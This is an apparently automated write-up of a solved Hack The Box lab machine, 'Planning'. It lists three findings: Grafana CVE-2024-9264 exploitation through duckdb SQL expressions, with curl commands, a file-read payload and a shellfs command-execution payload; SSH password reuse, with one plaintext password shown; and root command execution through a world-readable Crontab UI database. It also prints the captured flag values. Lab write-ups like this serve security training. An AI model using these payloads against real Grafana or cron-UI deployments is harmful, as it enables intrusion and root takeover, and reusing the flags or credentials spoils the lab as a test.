# Planning (HTB machine 660)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T15:06:45Z, IP `10.129.237.241`
- **ArTeX task** 47
- **User flag** `5ef523471da1129e7a675e80527fcf03` — accepted
- **Root flag** `fbe61199ad5b4fb0298cf041a73e21ad` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 154 blobs referencing `10.129.237.241`.
- ArTeX task `47`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Crontab UI credential leak and root command execution via world-readable crontab.db (finding #92, `privilege_escalation`)
  - **medium** — Password reuse: Grafana container admin password accepted for host SSH user enzo (finding #93, `credential_reuse`)
  - **critical** — Grafana 11.0.0 on grafana.planning.htb: the experimental SQL Expressions endpoint (/api/ds/query?ds_type=__expr__&expression=true) passes user-controlled SQL … (finding #94, `CVE-2024-9264 (SQL Injection / duckdb RCE)`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.237.241 (planning.htb), Linux, Easy box. (finding #92)
- Interface: Crontab UI (Node/Express, Crontab UI title) on 127.0.0.1:8000, HTTP Basic Auth, account root. (finding #92)
- Data store: /opt/crontabs/crontab.db — mode 0644, owner root:root, 737 bytes, read by enzo. (finding #92)
- Exposed parameters: POST /save (name, command, schedule, logging, _id), POST /runjob (_id). (finding #92)
- Secondary exposure of the same root cause: the file also reveals internal topology/secret material of the Grafana backup pipeline (/usr/bin/docker save root_grafana -o /var/backups/grafana.tar, zip -P ...). (finding #92)
- Prerequisite: any local shell account (violated via the separate Grafana CVE-2024-9264 finding, node 622 / finding 93 — different root cause, not a duplicate of this report). Related condition: ss -ltn shows 127.0.0.1:8000, 127.0.0.1:3000, 127.0.0.1:3306 bound to … (finding #92)
- Asset: 10.129.237.241 (planning), service 22/tcp OpenSSH 9.6p1 Ubuntu (Ubuntu 24.04). (finding #93)
- Account: local user enzo (uid=1000, gid=1000, groups=1000(enzo), no sudo). (finding #93)
- Secret: <redacted>, identical to GF_SECURITY_ADMIN_PASSWORD (user enzo) of the Grafana 11.0.0 container reachable at grafana.planning.htb (127.0.0.1:3000). (finding #93)
- Not affected / out of scope here: the Grafana admin web login (admin:<redacted>) and the Crontab UI password are separate credentials covered by other findings. (finding #93)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #92 (critical, `privilege_escalation`) — Crontab UI credential leak and root command execution via world-readable crontab.db**
- **Attack path:** On the HackTheBox host planning (10.129.237.241) the file /opt/crontabs/crontab.db is world-readable (-rw-r--r-- root root, 737 bytes). It belongs to the Crontab UI service listening on 127.0.0.1:8000, which runs as root, and it stores jobs in cleartext — including a zip -P <password omitted> backup command. That same string is the Basic-Auth password of the UI's root account. Any local user (here enzo, obtained through the separate Grafana SQL-injection finding on this host) can read the file, reach the loopback-only UI through an SSH direct-tcpip forward, create a job, and hit /runjob to execute arbitrary commands as root — yielding /root/root.txt.
- **Reproduction / commands:** (1) Obtain a local shell as enzo (password RioTecRANDEntANT!, recovered from the Grafana SQLite DB through the separate Grafana finding). (2) Confirm the leak and the listener: ssh enzo@10.129.237.241 ls -la /opt/crontabs/crontab.db ; cat /opt/crontabs/crontab.db (3) From the attacking container (no ssh binary — use paramiko), open an SSH direct-tcpip channel to 127.0.0.1:8000 and expose it locally on 127.0.0.1:18000, then speak HTTP to the UI with Basic auth root:<redacted> (script in the PoC section). (4) Verify authentication: GET / → 200 with <title>Crontab UI</title>.

**Finding #93 (medium, `credential_reuse`) — Password reuse: Grafana container admin password accepted for host SSH user enzo**
- **Attack path:** The Grafana container on the Planning host is configured with GF_SECURITY_ADMIN_USER=enzo and GF_SECURITY_ADMIN_PASSWORD=<redacted> That exact container-admin secret is reused verbatim as the host SSH password for the local Linux account enzo, so anyone able to read the container environment (a Grafana RCE/foot-hold) can log straight into the host over SSH and read user.txt.
- **Reproduction / commands:** (1) Confirm the SSH service: nmap -p22 -sV 10.129.237.241 → 22/tcp open ssh OpenSSH 9.6p1 Ubuntu. (2) Obtain the container secret (documented for this retired box): run a command in the Grafana container and read env, which contains GF_SECURITY_ADMIN_USER=enzo and GF_SECURITY_ADMIN_PASSWORD=<redacted> (3) Log in to the host with that pair (the ssh binary is absent in this environment, so use paramiko): (4) Observe the shell as enzo on host planning and the user flag.

**Finding #94 (critical, `CVE-2024-9264 (SQL Injection / duckdb RCE)`) — Grafana 11.0.0 on grafana.planning.htb: the experimental SQL Expressions endpoint (/api/ds/query?ds_type=__expr__&expression=true) passes user-controlled SQL to duckdb, giving an …**
- **Attack path:** Grafana 11.0.0 on grafana.planning.htb (10.129.237.241:80 → nginx → 127.0.0.1:3000) has the experimental SQL Expressions feature enabled: POST /api/ds/query?ds_type=__expr__&expression=true forwards a user-supplied expression string to the bundled duckdb binary with insufficient sanitization (CVE-2024-9264). With an authenticated session, three crafted expressions read arbitrary files inside the Grafana container (the complete /etc/passwd), invoked OS commands as uid 0 through duckdb's shellfs community extension, and returned uid=0(root) output.
- **Reproduction / commands:** (1) Confirm the vulnerable version: curl -s --noproxy '*' --resolve grafana.planning.htb:80:10.129.237.241 http://grafana.planning.htb/api/health → {"commit":"83b9528...","database":"ok","version":"11.0.0"}. (2) Obtain an admin session. Here the machine-supplied admin password <password omitted> was proven to match the stored hash, but an earlier 680-request password spray had tripped Grafana's brute-force lockout (all logins → 401 password-auth.failed), so the password was … (3) Arbitrary file read — write q1.json: {"from":"1724796000000","to":"1724803200000","queries":[{"refId":"A","datasource":{"type":"__expr__","uid":"__expr__","name":"Expression"},"type":"sql","expression":"SELECT content FROM read_blob('/etc/passwd')"}]} curl -s -b cj.txt … (4) Command execution — write q2.json with "expression":"SELECT 1; install shellfs from community; LOAD shellfs; SELECT * FROM read_csv('id >/tmp/g_out 2>&1 | ')" and POST it to the same endpoint (status 200).

### Privilege escalation

- **Finding #92 (critical) — Crontab UI credential leak and root command execution via world-readable crontab.db:** On the HackTheBox host planning (10.129.237.241) the file /opt/crontabs/crontab.db is world-readable (-rw-r--r-- root root, 737 bytes). It belongs to the Crontab UI service listening on 127.0.0.1:8000, which runs as root, and it stores jobs in cleartext — including a zip -P <password omitted> backup command. That same string is the Basic-Auth password of the UI's root account. Any local user (here enzo, obtained through the separate Grafana SQL-injection finding on this …
- **Finding #94 (critical) — Grafana 11.0.0 on grafana.planning.htb: the experimental SQL Expressions endpoint (/api/ds/query?ds_type=__expr__&expression=true) passes …:** Grafana 11.0.0 on grafana.planning.htb (10.129.237.241:80 → nginx → 127.0.0.1:3000) has the experimental SQL Expressions feature enabled: POST /api/ds/query?ds_type=__expr__&expression=true forwards a user-supplied expression string to the bundled duckdb binary with insufficient sanitization (CVE-2024-9264). With an authenticated session, three crafted expressions read arbitrary files inside the Grafana container (the complete /etc/passwd), invoked OS commands as uid 0 …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 660).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=47` has status `done`, completed `2026-11-26T15:23:51.94443+00:00`.
- Findings recorded for this task: 3 (finding IDs #92, #93, #94).
- Measured impact recorded in finding reports: #92: 1 of 1 credentials in /opt/crontabs/crontab.db was usable: root:<redacted> authenticated on the first attempt (GET / → HTTP 200, <title>Crontab UI</title>); 0 failed logins. 2 of 2 existing job records were readable, including the full command line of the "Grafana backup" job … | #93: Host SSH authentication with enzo / RioTecRANDEntANT!: 1 of 1 attempt succeeded, returning uid=1000(enzo) on planning and the user flag (executed live). Generic guessing of the same account: 0 of 30 candidate passwords accepted (password, <password omitted>, Planning, <password …

### Source references

- Queue entry: `notes/queue.json` (id 660, slug `planning-660`, state `solved`, retired `true`).
- Task record: `data/tasks/47/` (79 files; task name `HTB Planning (10.129.237.241)`).
- Local ARTEX task DB findings: #92, #93, #94.
- Captured transcripts: `data/transcripts/conv-93.jsonl`, `data/transcripts/conv-94.jsonl`, `data/transcripts/conv-95.jsonl`, `data/transcripts/exp47-planner.jsonl`, `data/transcripts/exp47-worker-i614.jsonl`, `data/transcripts/exp47-worker-i617.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 154 blobs referencing `10.129.237.241`.
- Historical ARTEX run log: `.work/logs/box-660.log` (main checkout).
